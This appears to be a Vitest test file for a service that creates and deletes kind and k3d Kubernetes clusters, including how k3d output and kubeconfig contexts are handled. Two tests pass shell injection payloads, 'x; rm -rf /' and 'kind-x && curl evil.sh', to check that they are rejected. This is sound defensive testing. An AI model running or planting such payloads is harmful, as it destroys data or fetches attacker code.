import { describe, it, expect, vi, beforeEach } from 'vitest';
import { ClusterManagementService } from '../services/cluster/cluster-management-service';
import { pluginEventBus } from '../services/plugins/plugin-events';
import { safeExec } from '../utils/safe-exec';

vi.mock('../utils/safe-exec', async (importOriginal) => ({
  ...(await importOriginal<typeof import('../utils/safe-exec')>()),
  safeExec: vi.fn(),
}));

vi.mock('../services/plugins/plugin-events', () => ({
  pluginEventBus: {
    emitClusterConnected: vi.fn(),
    emitClusterDisconnected: vi.fn(),
  },
}));

const mockSafeExec = vi.mocked(safeExec);

/** All safeExec calls as "tool arg1 arg2…" strings, for readable asserts. */
function calledCommands(): string[] {
  return mockSafeExec.mock.calls.map(
    ([tool, args]) => `${tool} ${(args as string[]).join(' ')}`
  );
}

/** A line as k3d 5.9.0 writes it, in colour even without a terminal. */
const k3dLine = (colour: number, level: string, text: string) =>
  `\x1b[${colour}m${level}\x1b[0m[0000] ${text} \n`;
const k3dInfo = (text: string) => k3dLine(36, 'INFO', text);
const k3dError = (text: string) => k3dLine(31, 'ERRO', text);

/** k3d ends well with this output, and the kubeconfig has its context. */
function k3dEndsWell(output: { stdout: string; stderr: string }) {
  let contexts = ['k3d-demo', 'other-context'];
  mockSafeExec.mockImplementation(async (tool, args) => {
    if (tool === 'k3d') return output;
    if (args.includes('delete-context')) {
      contexts = contexts.filter((context) => !args.includes(context));
      return { stdout: '', stderr: '' };
    }
    return { stdout: contexts.join('\n'), stderr: '' };
  });
}

describe('ClusterManagementService', () => {
  let service: ClusterManagementService;

  beforeEach(() => {
    vi.clearAllMocks();
    service = new ClusterManagementService();
    // Default success for exec
    mockSafeExec.mockResolvedValue({ stdout: '', stderr: '' });
  });

  describe('createCluster', () => {
    it('should create a kind cluster successfully', async () => {
      const result = await service.createCluster('test-cluster', 'kind');

      expect(mockSafeExec).toHaveBeenCalledWith('kind', [
        'create',
        'cluster',
        '--name',
        'test-cluster',
      ]);
      expect(result).toEqual({ success: true });
    });

    it('should create a k3d cluster successfully', async () => {
      const result = await service.createCluster('test-cluster', 'k3d');

      expect(mockSafeExec).toHaveBeenCalledWith('k3d', [
        'cluster',
        'create',
        'test-cluster',
      ]);
      expect(result).toEqual({ success: true });
    });

    it('should handle creation errors', async () => {
      mockSafeExec.mockRejectedValue(new Error('Creation failed'));

      const result = await service.createCluster('test-cluster', 'kind');

      expect(result).toEqual({ success: false, error: 'Creation failed' });
    });

    it('should reject invalid cluster names (injection attempt)', async () => {
      const result = await service.createCluster('x; rm -rf /', 'kind');

      expect(result.success).toBe(false);
      expect(result.error).toContain('Invalid cluster name');
      expect(mockSafeExec).not.toHaveBeenCalled();
    });

    it('should reject unknown providers', async () => {
      const result = await service.createCluster(
        'test-cluster',
        'evil' as 'kind'
      );

      expect(result.success).toBe(false);
      expect(result.error).toContain('Invalid provider');
      expect(mockSafeExec).not.toHaveBeenCalled();
    });
  });

  describe('deleteCluster', () => {
    it('should delete a kind cluster and verify context removal', async () => {
      let getContextsCallCount = 0;
      mockSafeExec.mockImplementation(async (tool, args) => {
        const cmd = `${tool} ${(args as string[]).join(' ')}`;
        if (cmd === 'kubectl config get-contexts -o name') {
          getContextsCallCount++;
          if (getContextsCallCount === 1) {
            // First check: context exists
            return { stdout: 'kind-test-cluster\nother-context', stderr: '' };
          }
          // Verification: context gone
          return { stdout: 'other-context', stderr: '' };
        }
        return { stdout: '', stderr: '' };
      });

      const result = await service.deleteCluster('kind-test-cluster');

      expect(calledCommands()).toContain(
        'kind delete cluster --name test-cluster'
      );
      expect(calledCommands()).toContain(
        'kubectl config delete-context kind-test-cluster'
      );
      expect(result).toEqual({ success: true });
    });

    it('should handle deletion errors and return failure', async () => {
      mockSafeExec.mockImplementation(async (tool) => {
        if (tool === 'kind') {
          throw new Error('Cluster not found');
        }
        return { stdout: '', stderr: '' };
      });

      const result = await service.deleteCluster('kind-test-cluster');

      expect(calledCommands()).toContain(
        'kind delete cluster --name test-cluster'
      );
      expect(result.success).toBe(false);
      expect(result.error).toContain('Cluster not found');
    });

    it('should handle context check errors without failing the whole process', async () => {
      let contextCalls = 0;
      mockSafeExec.mockImplementation(async (tool, args) => {
        const cmd = `${tool} ${(args as string[]).join(' ')}`;
        if (cmd.includes('config get-contexts')) {
          contextCalls++;
          if (contextCalls === 1) {
            throw new Error('Kubeconfig error');
          }
          return { stdout: '', stderr: '' }; // final verification succeeds
        }
        return { stdout: '', stderr: '' };
      });

      const result = await service.deleteCluster('kind-test-cluster');

      // Should still return success if the main deletion succeeded
      expect(result.success).toBe(true);
    });

    it('should delete a k3d cluster', async () => {
      const result = await service.deleteCluster('k3d-test');

      expect(calledCommands()).toContain('k3d cluster delete test');
      expect(result.success).toBe(true);
    });

    it('should fail and keep the context when k3d could not ask Docker', async () => {
      k3dEndsWell({
        stdout: k3dInfo(
          "No nodes found for cluster 'demo', nothing to delete."
        ),
        stderr: k3dError(
          "Failed to get nodes for cluster 'demo': docker failed to get containers with labels 'map[k3d.cluster:demo]': failed to list containers: Cannot connect to the Docker daemon at tcp://127.0.0.1:1. Is the docker daemon running?"
        ),
      });

      const result = await service.deleteCluster('k3d-demo');

      expect(result).toEqual({
        success: false,
        error:
          "k3d: Failed to get nodes for cluster 'demo': docker failed to get containers with labels 'map[k3d.cluster:demo]': failed to list containers: Cannot connect to the Docker daemon at tcp://127.0.0.1:1. Is the docker daemon running?",
      });
      expect(calledCommands()).toEqual(['k3d cluster delete demo']);
      expect(pluginEventBus.emitClusterDisconnected).not.toHaveBeenCalled();
    });

    it('should fail when k3d left a container, although it says it is done', async () => {
      k3dEndsWell({
        stdout:
          k3dInfo("Deleting cluster 'demo'") +
          k3dInfo('Successfully deleted cluster demo!'),
        stderr:
          k3dError(
            'error getting loadbalancer config from k3d-demo-serverlb: runtime failed to read loadbalancer config'
          ) +
          k3dError(
            "docker failed to remove the container 'k3d-demo-server-0': Error response from daemon: cannot remove container: permission denied"
          ) +
          k3dError(
            'Could not remove fake files folder for node k3d-demo-server-0: access denied'
          ),
      });

      const result = await service.deleteCluster('k3d-demo');

      expect(result).toEqual({
        success: false,
        error:
          "k3d: docker failed to remove the container 'k3d-demo-server-0': cannot remove container: permission denied",
      });
      expect(calledCommands()).toEqual(['k3d cluster delete demo']);
      expect(pluginEventBus.emitClusterDisconnected).not.toHaveBeenCalled();
    });

    it.each([
      [
        'no longer exists',
        {
          stdout: k3dInfo(
            "No nodes found for cluster 'demo', nothing to delete."
          ),
          stderr: '',
        },
      ],
      [
        'was deleted, after an error about its load balancer',
        {
          stdout:
            k3dInfo("Deleting cluster 'demo'") +
            k3dInfo('Successfully deleted cluster demo!'),
          stderr: k3dError(
            'error getting loadbalancer config from k3d-demo-serverlb: runtime failed to read loadbalancer config'
          ),
        },
      ],
    ])(
      'should remove the context of a k3d cluster that %s',
      async (_what, output) => {
        k3dEndsWell(output);

        const result = await service.deleteCluster('k3d-demo');

        expect(result).toEqual({ success: true });
        expect(calledCommands()).toContain(
          'kubectl config delete-context k3d-demo'
        );
        expect(pluginEventBus.emitClusterDisconnected).toHaveBeenCalledWith({
          name: 'k3d-demo',
        });
      }
    );

    it.each([
      ['kind', 'kind delete cluster --name kind'],
      ['k3d', 'k3d cluster delete k3d'],
    ])(
      'should delete a cluster whose context is just "%s"',
      async (context, command) => {
        const result = await service.deleteCluster(`  ${context}  `);

        expect(calledCommands()[0]).toBe(command);
        expect(result.success).toBe(true);
      }
    );

    it('should handle non-kind/k3d contexts', async () => {
      const result = await service.deleteCluster('some-other-context');

      const commands = calledCommands();
      expect(commands.some((c) => c.startsWith('kind delete'))).toBe(false);
      expect(commands.some((c) => c.startsWith('k3d cluster delete'))).toBe(
        false
      );
      // But should have checked context
      expect(commands).toContain('kubectl config get-contexts -o name');
      expect(result.success).toBe(true);
    });

    it('should reject invalid context names (injection attempt)', async () => {
      const result = await service.deleteCluster('kind-x && curl evil.sh');

      expect(result.success).toBe(false);
      expect(result.error).toContain('Invalid context name');
      expect(mockSafeExec).not.toHaveBeenCalled();
    });
  });
});
